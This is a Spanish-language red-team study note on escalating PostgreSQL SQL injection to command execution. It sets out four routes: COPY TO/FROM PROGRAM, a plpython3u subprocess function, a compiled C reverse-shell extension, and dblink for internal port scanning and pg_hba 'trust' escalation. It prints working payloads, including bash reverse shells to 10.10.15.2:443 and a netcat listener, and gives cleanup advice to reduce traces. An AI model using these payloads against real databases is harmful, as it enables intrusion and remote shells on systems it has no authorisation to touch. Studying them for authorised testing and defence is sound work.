---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Las cuatro vías a RCE ordenadas por coste real: COPY FROM PROGRAM, lenguajes no confiables, extensiones C y dblink, y qué queda en PostgreSQL gestionado"
Fecha de actualización: 2026-12-14
Nota previa: "[[08 - PostgreSQL lectura y escritura de archivos]]"
Nota siguiente: "[[10 - Prevención de SQL Injection]]"
Area: "[[SQLi Avanzado.base|SQLi Avanzado]]"
---

La escalada máxima en PostgreSQL: convertir la SQLi en ejecución de comandos —el equivalente a [[10 - MSSQL ejecución de comandos con xp_cmdshell|`xp_cmdshell` en MSSQL]] o la [[08 - Escritura de archivos|web shell en MySQL]]—. Hay **cuatro** vías, y la diferencia de coste entre la primera y la tercera es de dos órdenes de magnitud.

# Reconocimiento previo: qué tienes

Antes de elegir vía, tres consultas que ahorran una hora:

```sql
SELECT current_setting('is_superuser');
SELECT rolname FROM pg_roles WHERE pg_has_role(current_user, oid, 'member');
SELECT name, default_version, installed_version FROM pg_available_extensions
  WHERE name IN ('plpython3u','plperlu','dblink','postgres_fdw','file_fdw');
```

<mark style="background: #FF5582A6;">La tercera es la que casi nadie lanza y la que más decide</mark>: `pg_available_extensions` lista lo que está **instalado en disco** y se puede activar con `CREATE EXTENSION`. Si `plpython3u` aparece ahí, la vía 2 convierte un trabajo de compilación cruzada en una sola sentencia.

# Vía 1: `COPY ... FROM PROGRAM`

La más barata cuando está disponible. `COPY` puede almacenar en una tabla la **salida de un programa**:

```sql
CREATE TABLE tmp(t TEXT);
COPY tmp FROM PROGRAM 'id';
SELECT * FROM tmp;       -- uid=119(postgres) gid=124(postgres) ...
DROP TABLE tmp;
```

Y en una sola línea, sin tabla intermedia, cuando solo quieres el efecto:

```sql
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.15.2/443 0>&1"';
```

> [!info]+
> A esta funcionalidad se le asignó <mark style="background: #FFB8EBA6;">`CVE-2019-9193`, pero el equipo de PostgreSQL la declaró *funcionalidad intencionada*, no una vulnerabilidad</mark>: solo es usable por superusuarios o por el rol `pg_execute_server_program`. El fallo real es conceder esos privilegios a la cuenta de la aplicación — que es exactamente lo que pasa en la práctica, porque alguien necesitaba un `COPY` para un informe.

Limitación de canal, igual que en la nota anterior: `COPY` es una **sentencia**, así que requiere stacked queries. En una inyección dentro de un `WHERE` sin `;`, esta vía no existe.

# Vía 2: lenguajes no confiables (PL/Python, PL/Perl)

La vía infravalorada, y casi siempre la mejor segunda opción. PostgreSQL puede ejecutar funciones escritas en Python o Perl, y esos lenguajes son *untrusted*: no restringen nada.

```sql
CREATE EXTENSION IF NOT EXISTS plpython3u;

CREATE OR REPLACE FUNCTION exec(cmd text) RETURNS text AS $$
  import subprocess
  return subprocess.check_output(cmd, shell=True).decode(errors='replace')
$$ LANGUAGE plpython3u;

SELECT exec('id');
SELECT exec('bash -c "bash -i >& /dev/tcp/10.10.15.2/443 0>&1"');
```

La documentación oficial lo dice así:

> *"PL/Python is only available as an "untrusted" language, meaning it does not offer any way of restricting what users can do in it and is therefore named `plpython3u`."*
>
> *"Only superusers can create functions in untrusted languages such as `plpython3u`."*

<mark style="background: #8000E1A6;">Requiere superusuario igual que las extensiones C, pero no requiere compilar nada, ni subir un binario por páginas de 2 kB, ni acertar la versión del servidor</mark>. Son tres sentencias contra las ~40 peticiones de la vía 3. El equivalente en Perl es `plperlu` con `system()`.

El requisito es que el paquete esté instalado en el servidor (`postgresql-plpython3-NN`), que es lo que verifica la consulta de reconocimiento.

# Vía 3: extensiones C (UDF)

Cuando no hay `COPY FROM PROGRAM` ni lenguajes no confiables, pero sí superusuario:

1. **Compilar** una extensión C que abra una reverse shell. <mark style="background: #FF5582A6;">Debe compilarse para la versión *major* exacta del objetivo</mark> (lo verifica `PG_MODULE_MAGIC`) y para su arquitectura:
   ```shell-session
   $ sudo apt install postgresql-server-dev-13
   $ gcc -I$(pg_config --includedir-server) -shared -fPIC -o pg_rev_shell.so pg_rev_shell.c
   ```
   La versión se obtiene antes con `SELECT version();`.
2. **Subir** el `.so` con [[08 - PostgreSQL lectura y escritura de archivos|large objects]] (`COPY` corrompería el binario).
3. **Cargar y ejecutar**:
   ```sql
   CREATE FUNCTION rev_shell(text, integer) RETURNS integer
     AS '/tmp/pg_rev_shell', 'rev_shell' LANGUAGE C STRICT;
   SELECT rev_shell('10.10.15.2', 443);
   ```
4. **Limpiar**: `DROP FUNCTION rev_shell;` y `lo_unlink(...)`.

La consulta "cuelga" mientras la shell está viva (el servidor espera a que la función termine), y en el listener (`nc -nvlp 443`) llega una shell como `postgres`.

> [!important]+
> **Permisos**: cargar extensiones en C requiere **siempre superusuario**. El lenguaje `C` es intrínsecamente *untrusted* —accede a memoria directamente— y PostgreSQL no permite marcarlo como *trusted*. Por eso, en la práctica, `COPY FROM PROGRAM` (accesible con un rol concreto, sin superusuario) suele ser una vía más realista que las extensiones.

> [!info]+
> **Automatización obligatoria.** Subir una `.so` de 20 kB son diez páginas de 2 kB, cada una un `INSERT`, cada uno una petición HTTP a través de la inyección, más la carga y el disparo. <mark style="background: #8000E1A6;">Hacerlo a mano es inviable</mark>: se escribe un script con `requests` (una función `sqli(q)` que inyecta, un bucle que trocea el binario en hex, y las llamadas finales). Es el caso de libro para [[01 - Oráculos no convencionales|un oráculo propio]] en lugar de pelearse con la herramienta.

# Vía 4: `dblink` y `postgres_fdw` — lo que queda sin RCE

Cuando no hay superusuario y ninguna de las anteriores funciona, `dblink` sigue dando dos cosas valiosas:

```sql
CREATE EXTENSION IF NOT EXISTS dblink;
SELECT * FROM dblink('host=10.0.0.5 port=6379 dbname=x user=x', 'SELECT 1') AS t(x text);
SELECT * FROM dblink('host=127.0.0.1 user=postgres dbname=postgres', 'SELECT version()') AS t(v text);
```

- **SSRF desde la base de datos**: el error que devuelve distingue "conexión rechazada" de "conexión establecida pero protocolo inválido", lo que convierte a PostgreSQL en un escáner de puertos de la red interna.
- <mark style="background: #FFB86CA6;">**Elevación vía `pg_hba.conf`**: si las conexiones locales están en `trust`</mark> —lo compruebas leyéndolo con [[08 - PostgreSQL lectura y escritura de archivos|`pg_read_file`]]—, `dblink` a `127.0.0.1` como `postgres` te conecta **sin contraseña** y ya eres superusuario. Entonces vuelves a la vía 1 o 2.

Esa cadena —leer `pg_hba.conf`, ver `trust`, reconectar por `dblink` como `postgres`— es la ruta de escalada más limpia que existe en PostgreSQL y no aparece en casi ningún material.

# PostgreSQL gestionado: la realidad de 2026

> [!warning]+
> En RDS, Cloud SQL o Azure Database **no existe el superusuario**. El rol más alto (`rds_superuser` y equivalentes) no puede crear funciones en C, no tiene `pg_execute_server_program`, y `plpython3u` no está disponible. <mark style="background: #FF5582A6;">Ahí la SQLi no escala a RCE por ninguna de las cuatro vías</mark>, y el impacto real se queda en los datos — que suele ser impacto de sobra para un informe.
>
> No pierdas media hora comprobando las cuatro vías: una consulta a `version()` suele delatar el entorno gestionado en el propio banner, y `SELECT current_setting('is_superuser')` devolviendo `off` en un entorno cloud cierra el asunto.

> [!warning]+
> **OPSEC y detección.** Limpia siempre: `DROP FUNCTION`, `DROP EXTENSION`, `lo_unlink`, borra la `.so` y las tablas temporales. Y asume que te vieron: <mark style="background: #FF5582A6;">un proceso hijo de `postgres` ejecutando `bash`, `sh` o `python` es una de las detecciones más fiables y extendidas que hay</mark> — cualquier EDR y cualquier regla de Sysmon/auditd la tiene. `CREATE EXTENSION plpython3u` y `CREATE FUNCTION ... LANGUAGE C` quedan además en el log del motor y en `pg_proc`. Qué deja cada vía y cómo se caza, en [[03 - Detección y telemetría de SQL injection]].

> [!info]+
> **RCE por SQLi según motor**: PostgreSQL (`COPY FROM PROGRAM`, `plpython3u`, extensiones C), [[10 - MSSQL ejecución de comandos con xp_cmdshell|MSSQL]] (`xp_cmdshell`, OLE Automation, ensamblados CLR), MySQL ([[08 - Escritura de archivos|web shell vía `INTO OUTFILE`]], UDF `lib_mysqludf_sys`), Oracle (`DBMS_SCHEDULER`, Java stored procedures). El patrón es siempre el mismo: abusar de una función del motor que toca el SO, condicionado a privilegios. El destino coincide con el de una [[00 - Introducción a Command Injection|command injection]] directa, alcanzado por otra puerta.

El criterio de elección entre las cuatro vías, con el reconocimiento previo y los límites de alcance, está resumido en [[15 - Playbook de SQL Injection avanzada]].

Tras ver todo lo que permite una SQLi avanzada, el cierre del path es cómo prevenirla: [[10 - Prevención de SQL Injection]].

> [!info]+ Fuentes
> - Citas textuales sobre PL/Python como lenguaje *untrusted* y la restricción a superusuarios: [PostgreSQL — PL/Python](https://www.postgresql.org/docs/current/plpython.html).
> - [PostgreSQL — `COPY ... FROM PROGRAM`](https://www.postgresql.org/docs/current/sql-copy.html) (requiere superuser o `pg_execute_server_program`) · [PostgreSQL Security team sobre CVE-2019-9193](https://www.postgresql.org/about/news/cve-2019-9193-not-a-security-vulnerability-1935/) · [C-Language Functions](https://www.postgresql.org/docs/current/xfunc-c.html) (`LANGUAGE C` reservado a superuser; `PG_MODULE_MAGIC`) · [`dblink`](https://www.postgresql.org/docs/current/dblink.html) · [`pg_available_extensions`](https://www.postgresql.org/docs/current/view-pg-available-extensions.html).
> - [AWS — Roles y limitaciones de `rds_superuser` en RDS for PostgreSQL](https://docs.aws.amazon.com/AmazonRDS/latest/UserGuide/Appendix.PostgreSQL.CommonDBATasks.Roles.html).
> - Consultado 2026-12-14.
